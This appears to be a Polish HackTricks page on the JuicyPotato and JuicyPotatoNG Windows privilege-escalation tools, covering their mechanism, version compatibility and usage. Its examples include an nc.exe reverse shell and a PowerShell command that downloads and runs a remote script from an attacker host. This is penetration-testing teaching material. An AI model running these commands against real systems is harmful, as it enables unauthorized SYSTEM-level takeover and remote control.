# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato jest przestarzały. Zazwyczaj działa w systemach Windows do wersji Windows 10 1803 / Windows Server 2016. Zmiany wprowadzone przez firmę Microsoft począwszy od Windows 10 1809 / Server 2019 zepsuły pierwotną metodę. W tych wersjach i nowszych warto rozważyć nowoczesne alternatywy, takie jak PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato i inne. Aktualne opcje i sposób użycia opisano na poniższej stronie.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (nadużywanie uprawnień „golden”) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Słodzona wersja_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, z odrobiną soku, czyli **kolejne narzędzie do lokalnego eskalowania uprawnień z kont usług systemu Windows do NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>JuicyPotato można pobrać z [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Szybkie informacje o zgodności

- Działa niezawodnie do Windows 10 1803 i Windows Server 2016, jeśli bieżący kontekst ma uprawnienie SeImpersonatePrivilege lub SeAssignPrimaryTokenPrivilege.
- Zablokowane przez zabezpieczenia wprowadzone przez Microsoft w Windows 10 1809 / Windows Server 2019 i nowszych. W tych wersjach należy wybrać jedną z powyższych alternatyw.

### Podsumowanie <a href="#summary" id="summary"></a>

[**Z pliku Readme projektu JuicyPotato**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) i jego [warianty](https://github.com/decoder-it/lonelypotato) wykorzystują łańcuch eskalacji uprawnień oparty na [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [usłudze](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) z nasłuchującym na porcie `127.0.0.1:6666` listenerem MiTM, gdy masz uprawnienie `SeImpersonate` lub `SeAssignPrimaryToken`. Podczas analizy kompilacji systemu Windows znaleźliśmy konfigurację, w której `BITS` było celowo wyłączone, a port `6666` był zajęty.

Postanowiliśmy uzbroić [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG): **Przywitajcie Juicy Potato**.

> Teorię opisano w artykule [Rotten Potato - eskalacja uprawnień z kont usług do SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/); warto też prześledzić łańcuch odnośników i materiałów źródłowych.<sup>[[4]](#references)</sup>

Oprócz `BITS` można nadużywać kilku serwerów COM. Muszą one jedynie:

1. dać się utworzyć przez bieżącego użytkownika, zazwyczaj „użytkownika usługi” mającego uprawnienia do impersonacji
2. implementować interfejs `IMarshal`
3. działać jako użytkownik z podwyższonymi uprawnieniami (SYSTEM, Administrator, …)

Po przeprowadzeniu testów uzyskaliśmy obszerną listę [interesujących identyfikatorów CLSID](http://ohpe.it/juicy-potato/CLSID/) i przetestowaliśmy ją w kilku wersjach systemu Windows.

### Soczyste szczegóły <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato umożliwia:<sup>[[1]](#references)</sup>

- **Docelowy CLSID** _wybierz dowolny CLSID._ [_Tutaj_](http://ohpe.it/juicy-potato/CLSID/) _znajdziesz listę uporządkowaną według systemu operacyjnego._
- **Port nasłuchiwania COM** _ustaw wybrany port nasłuchiwania COM (zamiast zakodowanego na stałe portu 6666 używanego przez marshaling)_
- **Adres IP nasłuchiwania COM** _powiąż serwer z dowolnym adresem IP_
- **Tryb tworzenia procesu** _w zależności od uprawnień podszywanego użytkownika możesz wybrać:_
  - `CreateProcessWithToken` (wymaga `SeImpersonate`)
  - `CreateProcessAsUser` (wymaga `SeAssignPrimaryToken`)
  - `both`
- **Proces do uruchomienia** _uruchom plik wykonywalny lub skrypt, jeśli exploit się powiedzie_
- **Argumenty procesu** _dostosuj argumenty uruchamianego procesu_
- **Adres serwera RPC** _aby działać w sposób trudniejszy do wykrycia, możesz uwierzytelnić się na zewnętrznym serwerze RPC_
- **Port serwera RPC** _przydatne, jeśli chcesz uwierzytelnić się na serwerze zewnętrznym, a zapora blokuje port `135`…_
- **Tryb TEST** _głównie do testów, np. testowania CLSID-ów. Tworzy obiekt DCOM i wyświetla użytkownika tokenu. Zobacz_ [_tutaj opis testowania_](http://ohpe.it/juicy-potato/Test/)

### Użycie <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Podsumowanie <a href="#final-thoughts" id="final-thoughts"></a>

[**z pliku Readme projektu juicy-potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Jeśli użytkownik ma uprawnienie `SeImpersonate` lub `SeAssignPrimaryToken`, uzyskujesz uprawnienia **SYSTEM**.

Niemal niemożliwe jest zapobieżenie nadużyciom wszystkich tych serwerów COM. Można rozważyć zmianę uprawnień tych obiektów za pomocą `DCOMCNFG`, ale powodzenia — to będzie trudne.

Właściwym rozwiązaniem jest ochrona wrażliwych kont i aplikacji działających na kontach `* SERVICE`. Zatrzymanie `DCOM` z pewnością utrudniłoby wykorzystanie tej luki, ale mogłoby poważnie wpłynąć na działanie systemu operacyjnego.

Źródło: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG (2022 i nowsze)

JuicyPotatoNG przywraca możliwość lokalnej eskalacji uprawnień w stylu JuicyPotato w nowoczesnym systemie Windows, łącząc:<sup>[[2]](#references)</sup>
- Rozwiązywanie OXID DCOM do lokalnego serwera RPC na wybranym porcie, co pozwala uniknąć starego, zakodowanego na stałe nasłuchu na 127.0.0.1:6666.
- Hak SSPI przechwytujący przychodzące uwierzytelnienie SYSTEM i umożliwiający podszywanie się pod tę tożsamość bez konieczności użycia RpcImpersonateClient; pozwala to również na użycie CreateProcessAsUser, gdy dostępne jest wyłącznie uprawnienie SeAssignPrimaryTokenPrivilege.
- Sposoby spełniania ograniczeń aktywacji DCOM (np. wcześniejszego wymogu przynależności do grupy INTERACTIVE podczas atakowania klas PrintNotify / ActiveX Installer Service).

Ważne uwagi (zmieniające się zachowanie w kolejnych kompilacjach):<sup>[[2]](#references)</sup>
- Wrzesień 2022: Początkowa technika działała na obsługiwanych systemach Windows 10/11 i Windows Server dzięki „sztuczce INTERACTIVE”.
- Aktualizacja autorów ze stycznia 2023 r.: Microsoft zablokował później sztuczkę INTERACTIVE. Inny CLSID ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) przywraca możliwość wykorzystania podatności, ale według wpisu autorów działa tylko w systemach Windows 11 / Server 2022.

Podstawowe użycie (więcej flag w pomocy):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Jeśli celem jest Windows 10 1809 / Server 2019, na którym klasyczny JuicyPotato został załatany, wybierz jedną z alternatyw podanych na górze (RoguePotato, PrintSpoofer, EfsPotato/GodPotato itd.). Przydatność NG może zależeć od kompilacji i stanu usługi.

## <span class="translation-source-anchor" id="examples"></span>Przykłady

Uwaga: odwiedź [tę stronę](https://ohpe.it/juicy-potato/CLSID/), aby zobaczyć listę CLSID-ów do wypróbowania.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Uzyskaj powłokę zwrotną nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Powłoka zwrotna PowerShell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Uruchom nowe okno CMD (jeśli masz dostęp przez RDP)

![Powłoka zwrotna PowerShell — uruchom nowe okno CMD (jeśli masz dostęp przez RDP): Uruchom nowe okno CMD (jeśli masz dostęp przez RDP)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Problemy z CLSID

Często domyślny CLSID używany przez JuicyPotato **nie działa** i exploit kończy się niepowodzeniem. Zwykle trzeba podjąć kilka prób, aby znaleźć **działający CLSID**. Aby uzyskać listę CLSID-ów do wypróbowania w konkretnym systemie operacyjnym, odwiedź tę stronę:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Sprawdzanie CLSID-ów**

Na początek potrzebne będą dodatkowe pliki wykonywalne oprócz juicypotato.exe.

Pobierz [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) i załaduj go do sesji PS, a następnie pobierz i uruchom [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Ten skrypt utworzy listę możliwych CLSID-ów do przetestowania.

Następnie pobierz [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)(zmień ścieżkę do listy CLSID-ów i pliku wykonywalnego juicypotato) i uruchom go. Skrypt zacznie testować każdy CLSID, a **zmiana numeru portu będzie oznaczać, że CLSID zadziałał**.

**Sprawdź** działające CLSID-y **za pomocą parametru -c**

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Plik README projektu Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Daj JuicyPotato drugą szansę: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Strona projektu Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato — eskalacja uprawnień z kont usługowych do SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
